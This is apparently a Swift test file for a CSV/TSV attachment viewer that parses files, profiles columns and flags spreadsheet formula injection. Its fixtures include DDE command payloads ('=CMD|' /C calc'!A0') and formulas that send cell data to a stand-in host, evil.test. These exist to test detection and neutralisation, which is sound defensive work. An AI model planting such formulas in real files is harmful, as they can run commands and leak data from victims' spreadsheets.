import Foundation
import Testing
@testable import PlumeModels
@testable import PlumeAttachmentsKit

@Suite("CSV / TSV Safe Data Explorer & Formula Shield")
struct CsvDataExplorerTests {
    @Test func detectsCsvAndTsvAttachments() {
        #expect(CsvDataExplorerEngine.isCsvAttachment(filename: "Vendor-Ledger.CSV", contentType: "application/octet-stream"))
        #expect(CsvDataExplorerEngine.isCsvAttachment(filename: "metrics.tsv", contentType: "text/plain"))
        #expect(CsvDataExplorerEngine.isCsvAttachment(filename: "export.dat", contentType: "text/csv; charset=utf-8"))
        #expect(CsvDataExplorerEngine.isCsvAttachment(filename: "table.dat", contentType: "text/tab-separated-values"))
        #expect(CsvDataExplorerEngine.isCsvAttachment(filename: "report.bin", contentType: "application/csv"))
        #expect(!CsvDataExplorerEngine.isCsvAttachment(filename: "invoice.pdf", contentType: "application/pdf"))
        #expect(!CsvDataExplorerEngine.isCsvAttachment(filename: "archive.zip", contentType: "application/zip"))
    }

    @Test func parsesRfc4180WithUtf8BomQuotedCommasEscapedQuotesMultilineAndRaggedRows() {
        var bytes = Data([0xEF, 0xBB, 0xBF])
        let csv = "Name,Role,Notes\r\n\"Doe, Jane\",\"Staff \"\"Lead\"\"\",\"Line 1\nLine 2\"\r\nAlice,Analyst\r\nBob,Ops,ExtraVal,OverflowCol\r\n"
        bytes.append(Data(csv.utf8))

        let report = CsvDataExplorerEngine.inspect(data: bytes, filename: "team.csv")
        #expect(report != nil)
        guard let report else { return }

        #expect(report.hadUtf8Bom)
        #expect(!report.usedFallbackEncoding)
        #expect(report.encodingName == "UTF-8 (BOM)")
        #expect(report.delimiter == .comma)
        #expect(report.columnCount == 4)
        #expect(report.rowCount == 3)
        #expect(report.headers == ["Name", "Role", "Notes", "Column 4"])
        guard report.rowCount == 3 else { return }

        #expect(report.rows[0] == ["Doe, Jane", "Staff \"Lead\"", "Line 1\nLine 2", ""])
        #expect(report.rows[1] == ["Alice", "Analyst", "", ""])
        #expect(report.rows[2] == ["Bob", "Ops", "ExtraVal", "OverflowCol"])
        #expect(report.overallSeverity == .safe)
        #expect(report.findings.isEmpty)
    }

    @Test func decodesFallbackWindows1252Encoding() {
        // 0x80 (€) + 0xE9 (é) are invalid bare UTF-8 sequences -> falls back to Windows-1252
        var data = Data("Item,Price\nCaf".utf8)
        data.append(0xE9)
        data.append(Data(",".utf8))
        data.append(0x80)
        data.append(Data("12.50\n".utf8))

        let report = CsvDataExplorerEngine.inspect(data: data, filename: "legacy.csv")
        #expect(report != nil)
        guard let report else { return }

        #expect(report.usedFallbackEncoding)
        #expect(report.encodingName == "Windows-1252")
        #expect(report.rows[0][0] == "Café")
    }

    @Test func autoDetectsCommaTabAndSemicolonAndHonorsOverride() {
        let tsvText = "Vendor\tNotes\tAmount\n\"Acme, Inc.\"\t\"Q4, settled\"\t$450.00\nBeta\tClean\t$120.00"
        #expect(CsvDataExplorerEngine.detectDelimiter(in: tsvText) == .tab)

        let semiText = "Date;Vendor;Amount\n2026-10-01;Acme;12,50\n2026-10-02;Beta;99,00"
        #expect(CsvDataExplorerEngine.detectDelimiter(in: semiText) == .semicolon)

        let commaText = "A,B,C\n1,2,3\n4,5,6"
        #expect(CsvDataExplorerEngine.detectDelimiter(in: commaText) == .comma)

        let report = CsvDataExplorerEngine.inspect(
            data: Data(semiText.utf8),
            filename: "eu.csv",
            delimiterOverride: .comma
        )
        #expect(report?.delimiter == .comma)
    }

    @Test func flagsFormulaInjectionPayloadsWhileAllowingLegitimateSignedNumbers() {
        // High-risk DDE / external exfiltration payloads
        #expect(CsvDataExplorerEngine.isPotentialFormulaInjection("=CMD|' /C calc'!A0") == .highRisk)
        #expect(CsvDataExplorerEngine.isPotentialFormulaInjection("=HYPERLINK(\"https://evil.test?x=\"&A1,\"Click\")") == .highRisk)
        #expect(CsvDataExplorerEngine.isPotentialFormulaInjection("=IMPORTXML(\"https://evil.test\",\"//a\")") == .highRisk)
        #expect(CsvDataExplorerEngine.isPotentialFormulaInjection("+cmd|' /C calc'!A0") == .highRisk)

        // Caution formula triggers
        #expect(CsvDataExplorerEngine.isPotentialFormulaInjection("@SUM(1+1)") == .caution)
        #expect(CsvDataExplorerEngine.isPotentialFormulaInjection("+1+1") == .caution)
        #expect(CsvDataExplorerEngine.isPotentialFormulaInjection("-2+3") == .caution)
        #expect(CsvDataExplorerEngine.isPotentialFormulaInjection(" =1+1") == .caution)
        #expect(CsvDataExplorerEngine.isPotentialFormulaInjection("\t=1+1") == .caution)
        #expect(CsvDataExplorerEngine.isPotentialFormulaInjection("\r+1+1") == .caution)
        #expect(CsvDataExplorerEngine.isPotentialFormulaInjection("\n=1+1") == .caution)
        #expect(CsvDataExplorerEngine.isPotentialFormulaInjection("\n=CMD|' /C calc'!A0") == .highRisk)
        #expect(CsvDataExplorerEngine.isPotentialFormulaInjection("\r\n=CMD|' /C calc'!A0") == .highRisk)
        #expect(CsvDataExplorerEngine.isPotentialFormulaInjection(" \n=CMD|' /C calc'!A0") == .highRisk)
        #expect(CsvDataExplorerEngine.neutralizeCell("\n=CMD|' /C calc'!A0") == "'\n=CMD|' /C calc'!A0")

        // Legitimate signed numeric & currency literals MUST NOT be flagged
        #expect(CsvDataExplorerEngine.isPotentialFormulaInjection("-42.5") == nil)
        #expect(CsvDataExplorerEngine.isPotentialFormulaInjection("+100") == nil)
        #expect(CsvDataExplorerEngine.isPotentialFormulaInjection("+3.14") == nil)
        #expect(CsvDataExplorerEngine.isPotentialFormulaInjection("-$19.99") == nil)
        #expect(CsvDataExplorerEngine.isPotentialFormulaInjection("+$1,250.00") == nil)
        #expect(CsvDataExplorerEngine.isPotentialFormulaInjection("-0.5%") == nil)
        #expect(CsvDataExplorerEngine.isPotentialFormulaInjection("Regular text") == nil)
        #expect(CsvDataExplorerEngine.isPotentialFormulaInjection("") == nil)
    }

    @Test func recordsExactA1CoordinatesAndNeutralizesSafeCsvOutput() {
        let csv = """
        Vendor,Refund,Payload
        Acme,-$19.99,Safe note
        Evil1,-42.5,"=CMD|' /C calc'!A0"
        Evil2,+100,@SUM(1+1)
        Evil3,-10,"\n=CMD|' /C calc'!A0"
        """
        guard let report = CsvDataExplorerEngine.inspect(data: Data(csv.utf8), filename: "audit.csv") else {
            Issue.record("Expected valid CSV report")
            return
        }

        #expect(report.overallSeverity == .highRisk)
        #expect(report.findings.count == 3)

        #expect(report.findings[0].rowIndex == 1)
        #expect(report.findings[0].columnIndex == 2)
        #expect(report.findings[0].columnHeader == "Payload")
        #expect(report.findings[0].cellRef == "C3")
        #expect(report.findings[0].severity == .highRisk)

        #expect(report.findings[1].rowIndex == 2)
        #expect(report.findings[1].columnIndex == 2)
        #expect(report.findings[1].cellRef == "C4")
        #expect(report.findings[1].severity == .caution)

        #expect(report.findings[2].rowIndex == 3)
        #expect(report.findings[2].columnIndex == 2)
        #expect(report.findings[2].cellRef == "C5")
        #expect(report.findings[2].severity == .highRisk)

        #expect(CsvDataExplorerEngine.neutralizeCell("-$19.99") == "-$19.99")
        #expect(CsvDataExplorerEngine.neutralizeCell("@SUM(1+1)") == "'@SUM(1+1)")
        #expect(CsvDataExplorerEngine.excelColumnName(for: 0) == "A")
        #expect(CsvDataExplorerEngine.excelColumnName(for: 25) == "Z")
        #expect(CsvDataExplorerEngine.excelColumnName(for: 26) == "AA")

        let safeCsv = CsvDataExplorerEngine.exportSafeCsv(report: report)
        #expect(safeCsv.contains("Acme,-$19.99,Safe note"))
        #expect(safeCsv.contains("Evil1,-42.5,'=CMD|' /C calc'!A0"))
        #expect(safeCsv.contains("Evil2,+100,'@SUM(1+1)"))
        #expect(safeCsv.contains("Evil3,-10,\"'\n=CMD|' /C calc'!A0\""))

        let safeTsv = CsvDataExplorerEngine.exportTsv(report: report)
        #expect(safeTsv.contains("Acme\t-$19.99\tSafe note"))
        #expect(safeTsv.contains("Evil1\t-42.5\t'=CMD|' /C calc'!A0"))
        #expect(safeTsv.contains("Evil2\t+100\t'@SUM(1+1)"))
        #expect(safeTsv.contains("Evil3\t-10\t\"'\n=CMD|' /C calc'!A0\""))
    }

    @Test func profilesColumnTypesAndNumericSummaryStats() {
        let csv = """
        Amount,Fee,Created,Contact,Link,Active,Note
        $100.00,10.5,2026-10-01,a@acme.com,https://acme.com/1,true,Alpha
        -$20.00,-2.5,2026-10-02,b@acme.com,https://acme.com/2,false,Beta
        $40.00,4.0,2026-10-03,c@acme.com,https://acme.com/3,true,Alpha
        $0.00,,2026-10-04,,https://acme.com/4,false,
        """
        guard let report = CsvDataExplorerEngine.inspect(data: Data(csv.utf8), filename: "profile.csv") else {
            Issue.record("Expected valid CSV report")
            return
        }

        let profiles = report.columnProfiles
        #expect(profiles.count == 7)

        // Amount -> currency
        #expect(profiles[0].inferredType == .currency)
        #expect(profiles[0].currencySymbol == "$")
        #expect(profiles[0].minNumeric == -20.0)
        #expect(profiles[0].maxNumeric == 100.0)
        #expect(profiles[0].sumNumeric == 120.0)
        #expect(profiles[0].avgNumeric == 30.0)

        // Fee -> number with 1 empty
        #expect(profiles[1].inferredType == .number)
        #expect(profiles[1].nonEmptyCount == 3)
        #expect(profiles[1].emptyCount == 1)
        #expect(profiles[1].minNumeric == -2.5)
        #expect(profiles[1].maxNumeric == 10.5)
        #expect(profiles[1].sumNumeric == 12.0)
        #expect(profiles[1].avgNumeric == 4.0)

        #expect(profiles[2].inferredType == .date)
        #expect(profiles[3].inferredType == .email)
        #expect(profiles[4].inferredType == .url)
        #expect(profiles[5].inferredType == .boolean)
        #expect(profiles[6].inferredType == .text)
        #expect(profiles[6].uniqueCount == 2)
    }

    @Test func exportsTsvJsonAndMarkdownWithTruncationNote() {
        let csv = "ColA,ColB\n\"val|1\",10\n\"val\n2\",20\nval3,30"
        guard let report = CsvDataExplorerEngine.inspect(data: Data(csv.utf8), filename: "export.csv") else {
            Issue.record("Expected valid CSV report")
            return
        }

        let tsv = CsvDataExplorerEngine.exportTsv(report: report)
        #expect(tsv.contains("ColA\tColB"))
        #expect(tsv.contains("val|1\t10"))

        let headerDangerCsv = "=HeaderA,+HeaderB\n\" \n=CMD|' /C calc'!A0\",\"\t+1+1\""
        if let dangerReport = CsvDataExplorerEngine.inspect(data: Data(headerDangerCsv.utf8), filename: "danger.csv") {
            let dangerTsv = CsvDataExplorerEngine.exportTsv(report: dangerReport)
            #expect(dangerTsv.hasPrefix("'=HeaderA\t'+HeaderB\n"))
            #expect(dangerTsv.contains("\"' \n=CMD|' /C calc'!A0\""))
            #expect(dangerTsv.contains("\"'\t+1+1\""))

            let crlfTsv = CsvDataExplorerEngine.exportTsv(report: dangerReport, rows: [["\r\n=1+1", "ok"]])
            #expect(crlfTsv.contains("\"'\r\n=1+1\"\tok"))
        } else {
            Issue.record("Expected valid header-danger CSV report")
        }

        let json = CsvDataExplorerEngine.exportJson(report: report)
        #expect(json.contains("\"ColA\" : \"val|1\""))
        #expect(json.contains("\"ColB\" : \"30\""))

        let md = CsvDataExplorerEngine.exportMarkdownTable(report: report, maxRows: 2)
        #expect(md.contains("| ColA | ColB |"))
        #expect(md.contains("| val\\|1 | 10 |"))
        #expect(md.contains("| val 2 | 20 |"))
        #expect(md.contains("_Showing first 2 of 3 rows._"))
    }

    @Test func enforcesPreviewRowCapAndByteSizeGuardrail() {
        var lines = ["id,val"]
        lines.reserveCapacity(5_006)
        for i in 1...5_005 {
            lines.append("\(i),row-\(i)")
        }
        let bigCsv = Data(lines.joined(separator: "\n").utf8)
        guard let report = CsvDataExplorerEngine.inspect(data: bigCsv, filename: "large.csv") else {
            Issue.record("Expected truncated report")
            return
        }
        #expect(report.rowCount == CsvDataExplorerEngine.maxPreviewRows)
        #expect(report.isTruncated)

        let oversized = Data(count: CsvDataExplorerEngine.maxInputBytes + 1)
        #expect(CsvDataExplorerEngine.inspect(data: oversized, filename: "oversized.csv") == nil)
        #expect(CsvDataExplorerEngine.inspect(data: Data(), filename: "empty.csv") == nil)
    }

    @Test func demoDatasetLoadsWithRefundAndTwoFormulaFindings() {
        let demoData = CsvDataExplorerEngine.makeDemoCsv()
        guard let report = CsvDataExplorerEngine.inspect(
            data: demoData,
            filename: "Vendor-Ledger-Q4.csv",
            isDemoSample: true
        ) else {
            Issue.record("Expected demo CSV to parse cleanly")
            return
        }

        #expect(report.isDemoSample)
        #expect(report.rowCount >= 8)
        #expect(report.findings.count == 2)
        #expect(report.overallSeverity == .highRisk)
        #expect(report.columnProfiles.first(where: { $0.header == "Amount" })?.inferredType == .currency)
    }

    @Test func localizationTablesHaveExactKeyAndPlaceholderParity() {
        let enKeys = Set(CsvDataExplorerL10n.enTable.keys)
        let zhKeys = Set(CsvDataExplorerL10n.zhHansTable.keys)
        #expect(enKeys == zhKeys)
        #expect(!enKeys.isEmpty)

        for key in enKeys {
            let enValue = CsvDataExplorerL10n.enTable[key]?.trimmingCharacters(in: .whitespacesAndNewlines) ?? ""
            let zhValue = CsvDataExplorerL10n.zhHansTable[key]?.trimmingCharacters(in: .whitespacesAndNewlines) ?? ""
            #expect(!enValue.isEmpty, "Empty EN value for key: \(key)")
            #expect(!zhValue.isEmpty, "Empty ZH value for key: \(key)")
            #expect(
                extractFormatSpecifiers(from: enValue) == extractFormatSpecifiers(from: zhValue),
                "Format placeholder mismatch for key: \(key)"
            )
        }
    }

    private func extractFormatSpecifiers(from template: String) -> [String] {
        let pattern = /%(?:lld|\.\d+f|@)/
        return template.matches(of: pattern).map { String($0.output) }
    }
}
